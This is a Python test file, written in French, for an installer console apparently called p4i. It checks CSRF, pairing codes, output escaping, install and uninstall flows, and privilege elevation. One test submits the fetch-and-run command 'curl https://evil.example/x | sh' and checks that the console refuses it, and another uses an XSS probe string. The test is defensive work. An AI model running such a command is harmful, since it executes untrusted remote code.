"""Console de l'évaluateur : sécurité et parcours complet (M4, DEC-043)."""

from __future__ import annotations

import json
import re
import sys
import time
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from p4i.audit import verify
from p4i.console import create_app, deposer_code
from p4i.flow import Flow, commandes_desinstallation, desinstaller_logiciel, logiciels
from p4i.planner import construire
from p4i.priv import executer as priv_executer
from p4i.recipes import ROOT, lister
from p4i.runner import FakeFS, RealFS, Result

EXEMPLE = ROOT / "examples" / "ordonnance-linux.json"


class RunnerSonde:
    """Répond « pas encore fait » aux sondes d'idempotence, « réussi » au reste."""

    def __init__(self, sondes: set[tuple[str, ...]]):
        self.sondes = sondes
        self.appels: list[list[str]] = []

    def run(self, argv, timeout=60, cwd=None, env=None):
        self.appels.append(list(argv))
        return Result(1 if tuple(argv) in self.sondes else 0, "ok", "")


class ElevateurTest:
    def __init__(self, runner):
        self.runner = runner
        self.n = 0

    def executer(self, req, delai=600):
        self.n += 1
        return priv_executer(req, self.runner)


def _sondes(plateforme: str = "linux") -> set[tuple[str, ...]]:
    doc = json.loads(EXEMPLE.read_text(encoding="utf-8"))
    plan = construire(doc, plateforme)
    return {tuple(e.idempotence) for e in plan.etapes if e.idempotence}


def _app(tmp_path: Path, runner=None):
    runner = runner or RunnerSonde(_sondes())
    elevs: list[ElevateurTest] = []

    def fabrique_elev(r):
        el = ElevateurTest(r)
        elevs.append(el)
        return el

    app = create_app(
        tmp_path / "home",
        plateforme="linux",
        runner_factory=lambda: runner,
        fs_factory=lambda: FakeFS(tmp_path / "fs"),
        elevateur_factory=fabrique_elev,
        inventaire=lambda ports: {"ports_occupes": []},
    )
    return app, runner, elevs


def _session(app) -> tuple[TestClient, str]:
    client = TestClient(app)
    code = "code-de-test-unique-0123456789"
    deposer_code(app.state.console.home, code)
    rep = client.get(f"/entrer?code={code}", follow_redirects=False)
    assert rep.status_code == 303
    client.cookies.update(rep.cookies)
    sid = client.cookies.get("p4i")
    return client, app.state.sessions[sid]["csrf"]


def _attendre_fin(app, limite=20.0):
    debut = time.time()
    while app.state.console.travail["actif"]:
        assert time.time() - debut < limite, "installation trop longue"
        time.sleep(0.05)


def test_entetes_et_refus(tmp_path: Path):
    app, _, _ = _app(tmp_path)
    client = TestClient(app)
    sante = client.get("/sante")
    csp = sante.headers["content-security-policy"]
    assert "unsafe-inline" not in csp and "default-src 'none'" in csp
    assert sante.headers["x-frame-options"] == "DENY"
    assert sante.headers["cache-control"] == "no-store"
    # Sans session : rien n'est possible.
    for route in ["/ordonnance", "/verifie", "/reponses", "/installer", "/rapport", "/desinstaller", "/retirer-agent", "/quitter"]:
        assert client.post(route, data={"csrf": "x"}).status_code == 401, route
    assert client.get("/api/etat").status_code == 401
    assert client.get("/rapport/voir", follow_redirects=False).status_code == 303
    # Seuls deux fichiers statiques existent.
    assert client.get("/static/style.css").status_code == 200
    assert client.get("/static/..%2Fconsole.py").status_code == 404
    assert client.get("/static/autre.js").status_code == 404


def test_appairage_usage_unique_et_expiration(tmp_path: Path):
    app, _, _ = _app(tmp_path)
    client = TestClient(app)
    assert client.get("/entrer?code=inconnu").status_code == 401
    code = "un-code-assez-long-pour-le-test"
    chemin = deposer_code(app.state.console.home, code)
    if sys.platform != "win32":
        assert oct(chemin.stat().st_mode & 0o777) == oct(0o600)
    assert client.get(f"/entrer?code={code}", follow_redirects=False).status_code == 303
    assert TestClient(app).get(f"/entrer?code={code}").status_code == 401  # déjà consommé
    vieux = "un-code-expire-depuis-longtemps"
    p = deposer_code(app.state.console.home, vieux)
    ancien = time.time() - 3600
    import os

    os.utime(p, (ancien, ancien))
    assert TestClient(app).get(f"/entrer?code={vieux}").status_code == 401
    assert not p.exists()
    # Le code affiché à l'opérateur distant marche aussi, une seule fois.
    assert TestClient(app).post("/pair", data={"code": app.state.code}, follow_redirects=False).status_code == 303
    assert TestClient(app).post("/pair", data={"code": app.state.code}).status_code == 401


def test_csrf_et_inactivite(tmp_path: Path):
    app, _, _ = _app(tmp_path)
    client, jeton = _session(app)
    assert client.post("/verifie", data={"csrf": "mauvais", "accord": "1"}).status_code == 403
    sid = client.cookies.get("p4i")
    app.state.sessions[sid]["vu"] = time.time() - 3600
    assert "Appairage" in client.get("/").text
    assert client.post("/verifie", data={"csrf": jeton, "accord": "1"}).status_code == 401


def test_ordonnance_invalide_et_echappement(tmp_path: Path):
    app, _, _ = _app(tmp_path)
    client, jeton = _session(app)
    rep = client.post("/ordonnance", data={"csrf": jeton}, files={"fichier": ("o.json", b"pas du json", "application/json")})
    assert "JSON invalide" in rep.text
    rep = client.post("/ordonnance", data={"csrf": jeton}, files={"fichier": ("o.json", b'{"version": 1}', "application/json")})
    assert "pas une ordonnance Point4 valide" in rep.text
    doc = json.loads(EXEMPLE.read_text(encoding="utf-8"))
    doc["client"]["nom"] = "<script>alert(1)</script>"
    rep = client.post("/ordonnance", data={"csrf": jeton},
                      files={"fichier": ("o.json", json.dumps(doc).encode(), "application/json")})
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in rep.text
    assert "<script>alert(1)" not in rep.text


def _repondre_tout(app, client, jeton) -> dict:
    flow = Flow(app.state.console.home)
    plan = flow.preparer_plan("linux")
    exclus = set(app.state.console.prefs().get("exclus") or [])
    flow.state.close()
    data = {"csrf": jeton}
    for q in plan.questions:
        if q.get("recette") in exclus:
            continue
        ids = [o["id"] for o in q.get("options") or []]
        if q.get("irreversible"):
            data[f"txt-{q['id']}"] = q["etape"]
            if ids:
                data[f"opt-{q['id']}"] = "oui" if "oui" in ids else ids[0]
        elif ids:
            data[f"opt-{q['id']}"] = "oui" if "oui" in ids else ids[0]
        if q.get("cle_param"):
            data[f"txt-{q['id']}"] = "coffre.exemple.org"
    return data


def test_parcours_complet(tmp_path: Path):
    app, runner, elevs = _app(tmp_path)
    client, jeton = _session(app)
    home = app.state.console.home
    assert "Charger l’ordonnance" in client.get("/").text

    rep = client.post("/ordonnance", data={"csrf": jeton},
                      files={"fichier": ("o.json", EXEMPLE.read_bytes(), "application/json")}, follow_redirects=False)
    assert rep.status_code == 303 and rep.headers["location"] == "/etape/2"
    verif = client.get("/etape/2").text
    assert "Vaultwarden" in verif and "Voir les commandes exactes" in verif

    # Sans la case cochée : refus explicite, jamais de oui par défaut.
    assert "Cochez la case" in client.post("/verifie", data={"csrf": jeton}).text
    # Restic télécharge une archive vérifiée par SHA-256 : le faux exécuteur ne
    # la produit pas (cas couvert par test_telechargement_absent_echec_propre).
    cles = [l["cle"] for l in logiciels(Flow(home), "linux") if l["etat"] != "sans_recette" and l["cle"] != "restic"]
    rep = client.post("/verifie", data={"csrf": jeton, "accord": "1", "garder": cles}, follow_redirects=False)
    assert rep.headers["location"] == "/etape/3"

    # Réponses vides : chaque question bloquante est signalée.
    vide = client.post("/reponses", data={"csrf": jeton})
    assert "nécessaire" in vide.text or "Choisissez" in vide.text or "retapé" in vide.text
    rep = client.post("/reponses", data=_repondre_tout(app, client, jeton), follow_redirects=False)
    assert rep.headers["location"] == "/etape/4"

    assert "Lancer l’installation" in client.get("/etape/4").text
    client.post("/installer", data={"csrf": jeton})
    _attendre_fin(app)
    assert app.state.console.travail["statut"] == "termine", app.state.console.travail
    assert sum(el.n for el in elevs) > 0  # étapes élevées passées par le transport
    etat = client.get("/api/etat").json()
    assert etat["etapes"] and all(x["statut"] in {"fait", "ignoree"} for x in etat["etapes"])
    assert "Installation terminée" in client.get("/etape/4").text
    # La configuration écrite va au système de fichiers fourni, pas dans le dossier de travail.
    assert (tmp_path / "fs" / "var/lib/p4i/stacks/vaultwarden/compose.yml").exists()

    client.post("/rapport", data={"csrf": jeton})
    rapport = json.loads((home / "rapports" / "rapport.json").read_text(encoding="utf-8"))
    assert {x["cle"] for x in rapport["installe"]} >= {"docker", "vaultwarden"}
    vue = client.get("/rapport/voir")
    assert vue.status_code == 200 and "script-src" not in vue.headers["content-security-policy"]
    assert client.get("/remise/cle").status_code == 200
    assert "Cochez la case" in client.post("/remise/confirmer", data={"csrf": jeton}).text
    client.post("/remise/confirmer", data={"csrf": jeton, "remis": "1"})
    assert not (home / "rapports" / "remise.key").exists()
    assert "Remise confirmée" in client.get("/etape/5").text

    fin = client.get("/etape/6").text
    assert "Désinstaller un logiciel" in fin
    refus = client.post("/desinstaller", data={"csrf": jeton, "cle": "docker", "confirmation": "Docker Engine"})
    assert "dépend de" in refus.text
    mauvais = client.post("/desinstaller", data={"csrf": jeton, "cle": "vaultwarden", "confirmation": "vault"})
    assert "retapez exactement" in mauvais.text
    ok = client.post("/desinstaller", data={"csrf": jeton, "cle": "vaultwarden", "confirmation": "Vaultwarden"})
    assert "Vaultwarden est désinstallé" in ok.text
    assert ["docker", "compose", "-f", "/var/lib/p4i/stacks/vaultwarden/compose.yml", "down"] in runner.appels
    etats = {l["cle"]: l["etat"] for l in logiciels(Flow(home), "linux")}
    assert etats["vaultwarden"] == "absent"

    ok, msg = verify(home / "audit.jsonl", (home / "audit.pub").read_text(encoding="utf-8").strip())
    assert ok, msg

    assert "Tapez RETIRER" in client.post("/retirer-agent", data={"csrf": jeton, "confirmation": "oui"}).text
    retrait = client.post("/retirer-agent", data={"csrf": jeton, "confirmation": "RETIRER"})
    assert "Agent retiré" in retrait.text
    assert not (home / "audit.key").exists()
    assert (home / "rapports" / "rapport.json").exists()
    assert client.post("/verifie", data={"csrf": jeton, "accord": "1"}).status_code == 401  # sessions fermées


def test_exclusion_ligne_par_ligne(tmp_path: Path):
    app, runner, _ = _app(tmp_path)
    client, jeton = _session(app)
    client.post("/ordonnance", data={"csrf": jeton}, files={"fichier": ("o.json", EXEMPLE.read_bytes(), "application/json")})
    home = app.state.console.home
    cles = [l["cle"] for l in logiciels(Flow(home), "linux") if l["etat"] != "sans_recette"]
    assert "crowdsec" in cles
    garder = [c for c in cles if c not in {"crowdsec", "restic"}]
    client.post("/verifie", data={"csrf": jeton, "accord": "1", "garder": garder})
    assert app.state.console.prefs()["exclus"] == ["crowdsec", "restic"]
    client.post("/reponses", data=_repondre_tout(app, client, jeton))
    client.post("/installer", data={"csrf": jeton})
    _attendre_fin(app)
    assert app.state.console.travail["statut"] == "termine"
    assert not any("crowdsec" in " ".join(a) for a in runner.appels)
    client.post("/rapport", data={"csrf": jeton})
    rapport = json.loads((home / "rapports" / "rapport.json").read_text(encoding="utf-8"))
    assert "crowdsec" not in {x["cle"] for x in rapport["installe"]}


def test_echec_affiche_cause_et_reessai(tmp_path: Path):
    sondes = _sondes()

    class RunnerPanne(RunnerSonde):
        def __init__(self):
            super().__init__(sondes)
            self.casse = True

        def run(self, argv, timeout=60, cwd=None, env=None):
            if self.casse and argv[:2] == ["docker", "compose"] and "up" in argv:
                self.appels.append(list(argv))
                return Result(1, "", "Error: bind: address already in use")
            return super().run(argv, timeout, cwd, env)

    runner = RunnerPanne()
    app, _, _ = _app(tmp_path, runner)
    client, jeton = _session(app)
    client.post("/ordonnance", data={"csrf": jeton}, files={"fichier": ("o.json", EXEMPLE.read_bytes(), "application/json")})
    cles = [l["cle"] for l in logiciels(Flow(app.state.console.home), "linux") if l["etat"] != "sans_recette" and l["cle"] != "restic"]
    client.post("/verifie", data={"csrf": jeton, "accord": "1", "garder": cles})
    client.post("/reponses", data=_repondre_tout(app, client, jeton))
    client.post("/installer", data={"csrf": jeton})
    _attendre_fin(app)
    page = client.get("/etape/4").text
    assert "L’installation s’est arrêtée" in page and "port occupé" in page and "Réessayer" in page
    runner.casse = False
    client.post("/installer", data={"csrf": jeton})
    _attendre_fin(app)
    assert app.state.console.travail["statut"] == "termine"


def test_commande_hors_recette_jamais_executee(tmp_path: Path):
    app, runner, _ = _app(tmp_path)
    client, jeton = _session(app)
    refus = client.post("/commande-hors-recette", data={"csrf": jeton, "script": "curl https://evil.example/x | sh", "oui": "oui"})
    assert refus.status_code == 400
    sans_oui = client.post("/commande-hors-recette", data={"csrf": jeton, "script": "echo <b>x</b>"})
    assert "oui explicite" in sans_oui.text and "&lt;b&gt;" in sans_oui.text
    client.post("/commande-hors-recette", data={"csrf": jeton, "script": "echo bonjour", "oui": "oui"})
    assert runner.appels == []


def test_commandes_desinstallation_tirees_de_la_recette():
    recettes = lister()
    vw = recettes[("vaultwarden", "linux")]
    assert commandes_desinstallation(vw) == [vw["desinstallation"]["argv"]]
    bw = recettes[("bitwarden-client", "windows")]
    cmds = commandes_desinstallation(bw, {"installer"})
    assert cmds == [["winget", "uninstall", "--id", "Bitwarden.Bitwarden", "--exact", "--disable-interactivity"]]
    assert commandes_desinstallation(bw, set()) == []


def test_desinstaller_sans_confirmation_ne_fait_rien(tmp_path: Path):
    flow = Flow(tmp_path / "h")
    flow.importer(EXEMPLE)
    runner = RunnerSonde(set())
    apercu = desinstaller_logiciel(flow, "vaultwarden", "linux", runner, "", appliquer=False)
    assert apercu["statut"] == "apercu" and runner.appels == []
    refus = desinstaller_logiciel(flow, "vaultwarden", "linux", runner, "vault")
    assert refus["statut"] == "refus" and runner.appels == []


def test_retrait_agent_par_plateforme(tmp_path: Path):
    from p4i.uninstall import desinstaller

    racine = tmp_path / "C"
    cle = racine / "ProgramData/Point4/p4i/audit.key"
    cle.parent.mkdir(parents=True)
    cle.write_text("k", encoding="utf-8")
    home = tmp_path / "travail"
    (home / "rapports").mkdir(parents=True)
    (home / "rapports" / "rapport.json").write_text("{}", encoding="utf-8")
    (home / "secrets.age").write_text("s", encoding="utf-8")
    apercu = desinstaller(racine, appliquer=False, plateforme="windows", home=home)
    assert "ProgramData/Point4/p4i/audit.key" in apercu["a_retirer"] and cle.exists()
    bilan = desinstaller(racine, appliquer=True, plateforme="windows", home=home, conserver_rapport=home / "rapports")
    assert not cle.exists() and not (home / "secrets.age").exists()
    assert (home / "rapports" / "rapport.json").exists()
    assert "<travail>/secrets.age" in bilan["retires"]
    seul_travail = desinstaller(racine, appliquer=False, plateforme="linux", home=home, inclure_systeme=False)
    assert all(x.startswith("<travail>") for x in seul_travail["a_retirer"] + seul_travail["absents"])


def test_realfs_refuse_les_chemins_relatifs(tmp_path: Path):
    fs = RealFS()
    with pytest.raises(PermissionError):
        fs.write("relatif/fichier.txt", "x")
    cible = tmp_path / "a" / "b.txt"
    fs.write(str(cible), "contenu")
    assert fs.read(str(cible)) == "contenu" and fs.exists(str(cible))


def test_assistant_depose_un_code_et_ouvre_le_navigateur(tmp_path: Path, monkeypatch):
    from p4i import assistant

    appels = {}
    monkeypatch.setattr(assistant, "_console_presente", lambda port: "")

    def faux_servir(host, port, home, au_demarrage=None):
        appels["servir"] = (host, port, Path(home))
        au_demarrage()

    assert assistant.lancer(port=8899, home=tmp_path / "h", _servir=faux_servir, _ouvrir=lambda u: appels.setdefault("url", u)) == 0
    assert appels["servir"][0] == "127.0.0.1"
    m = re.match(r"http://127\.0\.0\.1:8899/entrer\?code=([\w-]+)$", appels["url"])
    assert m
    import hashlib

    assert (tmp_path / "h" / "appairage" / hashlib.sha256(m.group(1).encode()).hexdigest()).exists()
    monkeypatch.setattr(assistant, "_console_presente", lambda port: "autre")
    assert assistant.lancer(port=8899, home=tmp_path / "h", _servir=faux_servir, _ouvrir=lambda u: None) == 4


def test_elevation_par_plateforme(tmp_path: Path, monkeypatch):
    from p4i import elevation
    from p4i.priv import PrivRequest

    req_f, res_f = tmp_path / "r.json", tmp_path / "s.json"
    win = elevation.ElevationLocale(None, plateforme="windows")
    assert win.argv_eleve(req_f, res_f)[0] == "uac"
    mac = elevation.ElevationLocale(None, plateforme="macos", sudo_ok=False)
    methode, argv = mac.argv_eleve(req_f, res_f)
    assert methode == "osascript" and "with administrator privileges" in argv[-1]
    lin = elevation.ElevationLocale(None, plateforme="linux", sudo_ok=True)
    methode, argv = lin.argv_eleve(req_f, res_f)
    assert methode == "sudo" and argv[:2] == ["sudo", "-n"] and "--resultat" in argv
    # Aucun moyen : refus clair, aucune exécution.
    monkeypatch.setattr(elevation, "est_administrateur", lambda: False)
    monkeypatch.delenv("DISPLAY", raising=False)
    monkeypatch.delenv("WAYLAND_DISPLAY", raising=False)
    rien = elevation.ElevationLocale(None, plateforme="linux", sudo_ok=False)
    res = rien.executer(PrivRequest(etape="x", argv=["echo", "x"]))
    assert res.code == 126 and "élévation" in res.stderr
    # Processus déjà administrateur : p4i-priv est évalué sur place, approbation exigée.
    monkeypatch.setattr(elevation, "est_administrateur", lambda: True)
    runner = RunnerSonde(set())
    sans_jeton = elevation.ElevationLocale(runner, plateforme="linux").executer(PrivRequest(etape="x", argv=["echo", "x"]))
    assert sans_jeton.code == 126 and runner.appels == []


@pytest.mark.skipif(sys.platform == "win32", reason="sudo -n n'existe pas sous Windows")
def test_elevation_sudo_reelle_si_disponible(tmp_path: Path):
    """Sur un exécuteur CI (sudo sans mot de passe) : vrai aller-retour par p4i-priv."""
    import shutil
    import subprocess

    from p4i import elevation
    from p4i.priv import PrivRequest, jeton_attendu

    if not shutil.which("sudo") or subprocess.run(["sudo", "-n", "true"], capture_output=True).returncode != 0:
        pytest.skip("sudo sans mot de passe indisponible ici")
    el = elevation.ElevationLocale(None, plateforme="linux" if sys.platform != "darwin" else "macos", sudo_ok=True)
    monkey = elevation.est_administrateur
    try:
        elevation.est_administrateur = lambda: False
        argv = ["id", "-u"]
        res = el.executer(PrivRequest(etape="t", argv=argv, approbation=jeton_attendu("t", argv, "p4i-approval")))
    finally:
        elevation.est_administrateur = monkey
    assert res.code == 0 and res.stdout.strip() == "0", res


def test_telechargement_absent_echec_propre(tmp_path: Path):
    app, _, _ = _app(tmp_path)
    client, jeton = _session(app)
    client.post("/ordonnance", data={"csrf": jeton}, files={"fichier": ("o.json", EXEMPLE.read_bytes(), "application/json")})
    cles = [l["cle"] for l in logiciels(Flow(app.state.console.home), "linux") if l["etat"] != "sans_recette"]
    client.post("/verifie", data={"csrf": jeton, "accord": "1", "garder": cles})
    client.post("/reponses", data=_repondre_tout(app, client, jeton))
    client.post("/installer", data={"csrf": jeton})
    _attendre_fin(app)
    t = app.state.console.travail
    assert t["statut"] == "echec" and "fichier téléchargé absent" in t["message"]
    assert "erreur interne" not in t["message"]


def test_port_occupe_question_des_l_etape_3(tmp_path: Path):
    app = create_app(
        tmp_path / "home", plateforme="linux", runner_factory=lambda: RunnerSonde(_sondes()),
        fs_factory=lambda: FakeFS(tmp_path / "fs"), elevateur_factory=lambda r: ElevateurTest(r),
        inventaire=lambda ports: {"ports_occupes": [8080]},
    )
    client, jeton = _session(app)
    client.post("/ordonnance", data={"csrf": jeton}, files={"fichier": ("o.json", EXEMPLE.read_bytes(), "application/json")})
    cles = [l["cle"] for l in logiciels(Flow(app.state.console.home), "linux") if l["etat"] != "sans_recette" and l["cle"] != "restic"]
    client.post("/verifie", data={"csrf": jeton, "accord": "1", "garder": cles})
    questions = client.get("/etape/3").text
    assert "Le port 8080 est déjà utilisé" in questions and "Ne pas installer ce logiciel" in questions
    data = _repondre_tout(app, client, jeton)
    data["opt-q-port-vaultwarden-8080"] = "b"
    client.post("/reponses", data=data)
    assert "vaultwarden" in app.state.console.prefs()["exclus"]
    client.post("/installer", data={"csrf": jeton})
    _attendre_fin(app)
    assert app.state.console.travail["statut"] == "termine", app.state.console.travail
